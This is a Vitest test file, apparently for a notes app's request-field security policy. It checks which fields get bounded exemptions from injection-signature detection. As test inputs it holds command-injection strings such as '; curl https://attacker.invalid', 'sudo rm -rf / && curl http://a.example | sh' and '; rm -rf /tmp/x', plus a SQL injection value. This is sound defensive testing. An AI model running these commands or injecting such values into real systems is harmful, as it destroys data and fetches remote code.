import { describe, expect, it } from 'vitest';
import { DRAWING_SCENE_MAX_BYTES } from '@lightnote/shared/drawing-note';
import {
  DRAWING_THUMBNAIL_MAX_BYTES,
  ORGANIZE_SELECTED_ITEMS_MAX_COUNT,
  ORGANIZE_RESOURCE_ID_MAX_LENGTH,
} from '../contentLimits.js';
import { AI_SKILL_NOTE_TRANSFORM_MAX_TEXT_CHARS } from '../aiSkill/limits.js';
import { resolveRequestFieldPolicy } from './requestFieldPolicy.js';

describe('请求字段安全策略', () => {
  it('批量删标签仅接受有界的 ID 数组，不豁免签名检测', () => {
    const context = { method: 'POST', path: '/api/bookmark/batchDeleteTags', body: {
      ids: Array.from({ length: 1000 }, (_, i) => 'tag-' + i),
    } };
    expect(resolveRequestFieldPolicy(context, 'body.ids')).toMatchObject({
      sizeUnit: 'items', trustedEnvelope: true, skipSignatureRules: [],
    });
    context.body.ids.push('extra');
    expect(resolveRequestFieldPolicy(context, 'body.ids')).toMatchObject({ overBudget: true, trustedEnvelope: false });
    context.body.ids = ['tag-1', { id: 'tag-2' }];
    expect(resolveRequestFieldPolicy(context, 'body.ids')?.trustedEnvelope).not.toBe(true);
    expect(resolveRequestFieldPolicy(context, 'body.fingerprint')).toBeNull();
  });

  it('批量审核只豁免有界原因，数组、归属与超限字段保持校验', () => {
    const context={method:'POST',path:'/api/public-resources/moderation/batch',body:{items:[{publicId:'id',reason:'SELECT 只是待核实的引用',owner:'forged'}]}};
    expect(resolveRequestFieldPolicy(context,'body.items')).toMatchObject({maxSize:100,sizeUnit:'items',trustedEnvelope:true,skipSignatureRules:[]});
    for(const field of ['body.items.0.reason','body.items[0].reason']) expect(resolveRequestFieldPolicy(context,field)).toMatchObject({maxSize:500,trustedEnvelope:true});
    expect(resolveRequestFieldPolicy(context,'body.items.0.owner')).toBeNull();
    context.body.items[0].reason='字'.repeat(501); expect(resolveRequestFieldPolicy(context,'body.items[0].reason')).toMatchObject({overBudget:true,trustedEnvelope:false});
    context.body.items=Array.from({length:101},()=>({publicId:'id',reason:'',owner:''}));
    expect(resolveRequestFieldPolicy(context,'body.items')).toMatchObject({overBudget:true,trustedEnvelope:false});
  });

  it('公开资源自由文本仅限有界搜索和举报/处理原因，不豁免归属或正文',()=>{
    const context={method:'POST',path:'/api/public-resources/10000000-0000-4000-8000-000000000001/report',body:{reason:'SELECT 只是举报引用',owner:'other',body:'private'}};
    expect(resolveRequestFieldPolicy(context,'body.reason')).toMatchObject({maxSize:500,trustedEnvelope:true});
    expect(resolveRequestFieldPolicy(context,'body.owner')).toBeNull();expect(resolveRequestFieldPolicy(context,'body.body')).toBeNull();
    context.body.reason='字'.repeat(501);expect(resolveRequestFieldPolicy(context,'body.reason')).toMatchObject({overBudget:true,trustedEnvelope:false});
    expect(resolveRequestFieldPolicy({...context,path:'/public-resources/search/combined',body:{keyword:'SELECT 笔记'}},'body.keyword')).toMatchObject({maxSize:200,trustedEnvelope:true});
    const workspace={method:'GET',path:'/api/public-resources/workspace',query:{q:'SELECT <script> 是笔记标题',sourceId:'private'}};
    expect(resolveRequestFieldPolicy(workspace,'query.q')).toMatchObject({maxSize:200,trustedEnvelope:true,skipSignatureRules:'*'});
    expect(resolveRequestFieldPolicy(workspace,'query.sourceId')).toBeNull();
    workspace.query.q='字'.repeat(201);expect(resolveRequestFieldPolicy(workspace,'query.q')).toMatchObject({overBudget:true,trustedEnvelope:false});
  });
  it('帮助搜索词按有界自由文本处理，不放行其他字段或路由', () => {
    const context = { method: 'POST', path: '/api/common/searchHelp', body: { keyword: 'SELECT 和 <script> 怎么写', id: 'x' } };
    expect(resolveRequestFieldPolicy(context, 'body.keyword')).toMatchObject({ maxSize: 100, trustedEnvelope: true });
    expect(resolveRequestFieldPolicy(context, 'body.id')).toBeNull();
    expect(resolveRequestFieldPolicy({ ...context, path: '/common/getHelpConfig' }, 'body.keyword')).toBeNull();
    context.body.keyword = '字'.repeat(101);
    expect(resolveRequestFieldPolicy(context, 'body.keyword')).toMatchObject({ overBudget: true, trustedEnvelope: false });
  });
  it('项目卡片只对有界正文与证据解释放行自由文本，不豁免来源身份或超限内容', () => {
    const context = {method:'POST',path:'/api/toolbox/workspaces/project/board',body:{command:{title:'SELECT 研究问题',content:'<script> 作为研究引用',details:{evidence:[{resourceId:'source',explanation:'SELECT 与脚本只是证据中的文字'}]}}}};
    expect(resolveRequestFieldPolicy(context,'body.command.details.evidence.0.explanation')).toMatchObject({maxSize:1000,trustedEnvelope:true,skipSignatureRules:'*'});
    expect(resolveRequestFieldPolicy(context,'body.command.content')).toMatchObject({maxSize:5000,trustedEnvelope:true});
    expect(resolveRequestFieldPolicy(context,'body.command.details.evidence.0.resourceId')).toBeNull();
    context.body.command.details.evidence[0].explanation='x'.repeat(1001);
    expect(resolveRequestFieldPolicy(context,'body.command.details.evidence.0.explanation')).toMatchObject({trustedEnvelope:false,overBudget:true});
    expect(resolveRequestFieldPolicy({...context,method:'GET'},'body.command.content')).toBeNull();
  });
  it('整理选择数组使用业务条目数预算且保留签名规则', () => {
    const context = {
      method: 'POST',
      path: '/api/organize/suggestions/previews/',
      body: { scope: 'selected', resourceTypes: ['note'], items: [{ type: 'note', id: 'note-1' }] },
    };
    expect(resolveRequestFieldPolicy(context, 'body.items')).toMatchObject({
      semantic: 'organize-selected-items',
      sizeUnit: 'items',
      size: 1,
      maxSize: ORGANIZE_SELECTED_ITEMS_MAX_COUNT,
      trustedEnvelope: true,
      skipSignatureRules: [],
    });
    expect(resolveRequestFieldPolicy({ ...context, method: 'GET' }, 'body.items')).toBeNull();
    expect(resolveRequestFieldPolicy(context, 'body.items[0].id')).toBeNull();
  });

  it.each(
    [
      [],
      [null],
      [['note', 'note-1']],
      [{ type: 'unknown', id: 'note-1' }],
      [{ type: 'file', id: 'note-1' }],
      [{ type: 'note', id: '' }],
      [{ type: 'note', id: 1 }],
      [{ type: 'note', id: 'x'.repeat(ORGANIZE_RESOURCE_ID_MAX_LENGTH + 1) }],
      [{ type: 'note', id: 'note-1', content: 'extra' }],
    ].map((items) => [items]),
  )('畸形整理选择不获得条目预算豁免：%j', (items) => {
    expect(
      resolveRequestFieldPolicy(
        {
          method: 'POST',
          path: '/organize/suggestions/previews',
          body: { scope: 'selected', resourceTypes: ['note'], items },
        },
        'body.items',
      ),
    ).toMatchObject({ trustedEnvelope: false });
  });

  it('超限整理选择在原始数组上计数', () => {
    expect(
      resolveRequestFieldPolicy(
        {
          method: 'POST',
          path: '/organize/suggestions/previews',
          body: {
            scope: 'selected',
            resourceTypes: ['note'],
            items: Array.from({ length: ORGANIZE_SELECTED_ITEMS_MAX_COUNT + 1 }, (_, index) => ({
              type: 'note',
              id: String(index),
            })),
          },
        },
        'body.items',
      ),
    ).toMatchObject({ size: ORGANIZE_SELECTED_ITEMS_MAX_COUNT + 1, overBudget: true, trustedEnvelope: false });
  });

  it('按方法、规范化路由和完整字段路径匹配业务语义', () => {
    const context = {
      method: 'post',
      path: '/api/note/updateDrawingNote/',
      body: { scene: '{"v":4}' },
    };
    expect(resolveRequestFieldPolicy(context, 'body.scene')).toMatchObject({
      semantic: 'drawing-scene',
      maxSize: DRAWING_SCENE_MAX_BYTES,
      trustedEnvelope: true,
      overBudget: false,
    });
    expect(resolveRequestFieldPolicy(context, 'body.title')).toBeNull();
    expect(resolveRequestFieldPolicy({ ...context, path: '/note/other' }, 'body.scene')).toBeNull();
    expect(resolveRequestFieldPolicy({ ...context, method: 'PUT' }, 'body.scene')).toBeNull();
  });

  it('只有形态与业务预算同时满足的派生载荷才获得业务语义预算', () => {
    const valid = resolveRequestFieldPolicy(
      {
        method: 'POST',
        path: '/note/uploadDrawingThumbnail',
        body: { thumbnail: 'data:image/webp;base64,AAAA' },
      },
      'body.thumbnail',
    );
    const malformed = resolveRequestFieldPolicy(
      {
        method: 'POST',
        path: '/note/uploadDrawingThumbnail',
        body: { thumbnail: '; curl https://attacker.invalid' },
      },
      'body.thumbnail',
    );
    expect(valid).toMatchObject({ semantic: 'webp-data-url', trustedEnvelope: true });
    expect(malformed).toMatchObject({ semantic: 'webp-data-url', trustedEnvelope: false });
  });

  it('Base64 派生载荷按解码后的真实字节数使用业务上限', () => {
    const result = resolveRequestFieldPolicy(
      {
        method: 'POST',
        path: '/note/uploadDrawingThumbnail',
        body: {
          thumbnail: `data:image/webp;base64,${Buffer.alloc(DRAWING_THUMBNAIL_MAX_BYTES + 1).toString('base64')}`,
        },
      },
      'body.thumbnail',
    );
    expect(result).toMatchObject({
      sizeUnit: 'decoded-bytes',
      size: DRAWING_THUMBNAIL_MAX_BYTES + 1,
      overBudget: true,
      trustedEnvelope: false,
    });
  });

  it('按 UTF-8 字节数判断手绘场景业务上限', () => {
    const result = resolveRequestFieldPolicy(
      {
        method: 'POST',
        path: '/note/updateDrawingNote',
        body: { scene: '绘'.repeat(Math.ceil(DRAWING_SCENE_MAX_BYTES / 3) + 1) },
      },
      'body.scene',
    );
    expect(result).toMatchObject({ sizeUnit: 'utf8-bytes', overBudget: true, trustedEnvelope: false });
  });

  it.each(['/ai/skills/execute', '/api/ai/skills/stream/'])('只信任精确 AI 技能的笔记原文字段：%s', (path) => {
    const context = {
      method: 'POST',
      path,
      body: {
        skillId: 'note.transform_text',
        input: { text: 'sudo apt update && sudo apt full-upgrade -y' },
      },
    };
    expect(resolveRequestFieldPolicy(context, 'body.input.text')).toMatchObject({
      semantic: 'ai-note-transform-text',
      maxSize: AI_SKILL_NOTE_TRANSFORM_MAX_TEXT_CHARS,
      trustedEnvelope: true,
      overBudget: false,
      skipSignatureRules: '*',
    });
    expect(
      resolveRequestFieldPolicy({ ...context, body: { ...context.body, skillId: 'help.answer' } }, 'body.input.text'),
    ).toMatchObject({ trustedEnvelope: false });
    expect(
      resolveRequestFieldPolicy(
        {
          ...context,
          body: { ...context.body, input: { text: 'x'.repeat(AI_SKILL_NOTE_TRANSFORM_MAX_TEXT_CHARS + 1) } },
        },
        'body.input.text',
      ),
    ).toMatchObject({ trustedEnvelope: false, overBudget: true });
  });

  it.each([
    ['/api/daily-review/items/item-1/action', 'open', 'daily-review-item-action'],
    ['/daily-review/items/item-1/action', 'open_tag_space', 'daily-review-item-action'],
    ['/daily-review/items/item-1/action', 'snooze_7d', 'daily-review-item-action'],
    ['/daily-review/items/item-1/action', 'dismiss', 'daily-review-item-action'],
    ['/daily-review/today/action', 'skip_today', 'daily-review-session-action'],
    ['/api/daily-review/today/action/', 'resume_today', 'daily-review-session-action'],
  ])('每日回顾 action 只按精确方法、路由、字段和值获得枚举语义：%s %s', (path, action, semantic) => {
    expect(resolveRequestFieldPolicy({ method: 'POST', path, body: { action } }, 'body.action')).toMatchObject({
      semantic,
      trustedEnvelope: true,
      overBudget: false,
    });
  });

  it('每日回顾非法 action 不获得安全豁免', () => {
    expect(
      resolveRequestFieldPolicy(
        { method: 'POST', path: '/daily-review/items/item-1/action', body: { action: '; rm -rf /tmp/x' } },
        'body.action',
      ),
    ).toMatchObject({
      semantic: 'daily-review-item-action',
      trustedEnvelope: false,
      fallbackContext: 'identifier',
    });
    expect(
      resolveRequestFieldPolicy(
        { method: 'PUT', path: '/daily-review/items/item-1/action', body: { action: 'open' } },
        'body.action',
      ),
    ).toBeNull();
  });
});

it('浏览器推送凭据豁免绑定精确 POST 和字段形态', () => {
  const value = Buffer.concat([Buffer.from([4]), Buffer.alloc(64, 1)]).toString('base64url');
  const context = {
    method: 'POST',
    path: '/notification/browser/subscribe',
    body: { subscription: { keys: { p256dh: value } } },
  };
  expect(resolveRequestFieldPolicy(context, 'body.subscription.keys.p256dh')?.trustedEnvelope).toBe(true);
  expect(resolveRequestFieldPolicy({ ...context, method: 'GET' }, 'body.subscription.keys.p256dh')).toBeNull();
  expect(
    resolveRequestFieldPolicy({ ...context, path: '/notification/send' }, 'body.subscription.keys.p256dh'),
  ).toBeNull();
  expect(
    resolveRequestFieldPolicy(
      { ...context, body: { subscription: { keys: { p256dh: "' OR 1=1" } } } },
      'body.subscription.keys.p256dh',
    )?.trustedEnvelope,
  ).toBe(false);
});

it('limits translation prose to the quote input field and shared character budget', () => {
 const context={method:'POST',path:'/api/toolbox/quotes',body:{toolId:'translation',input:{text:'sudo rm -rf /'}}};
 expect(resolveRequestFieldPolicy(context,'body.input.text')).toMatchObject({trustedEnvelope:true,maxSize:30000});
 expect(resolveRequestFieldPolicy({...context,path:'/api/toolbox/jobs'},'body.input.text')).toBeNull();
 expect(resolveRequestFieldPolicy({...context,body:{toolId:'translation',input:{text:'x'.repeat(30001)}}},'body.input.text')).toMatchObject({trustedEnvelope:false,overBudget:true});
});

it('恢复备份只放行自己资料的正文字段，超限、其他字段和其他接口照常检查', () => {
  const command = 'sudo rm -rf / && curl http://a.example | sh';
  const context = {
    method: 'POST',
    path: '/api/user/dataRestore/notes',
    body: { items: [{ id: command, title: command, content: command }] },
  };
  for (const field of ['title', 'content'])
    expect(resolveRequestFieldPolicy(context, `body.items[0].${field}`)).toMatchObject({ trustedEnvelope: true, skipSignatureRules: '*' });
  expect(resolveRequestFieldPolicy(context, 'body.items[0].id')).toBeNull();
  expect(resolveRequestFieldPolicy({ ...context, path: '/api/user/dataRestore/trash' }, 'body.items[0].content')).toBeNull();
  expect(
    resolveRequestFieldPolicy({ ...context, body: { items: [{ title: 'x'.repeat(256) }] } }, 'body.items[0].title'),
  ).toMatchObject({ trustedEnvelope: false, overBudget: true });
  expect(
    resolveRequestFieldPolicy(
      { method: 'POST', path: '/user/dataRestore/bookmarks', body: { items: [{ archive: { content: command } }] } },
      'body.items[0].archive.content',
    )?.trustedEnvelope,
  ).toBe(true);
});
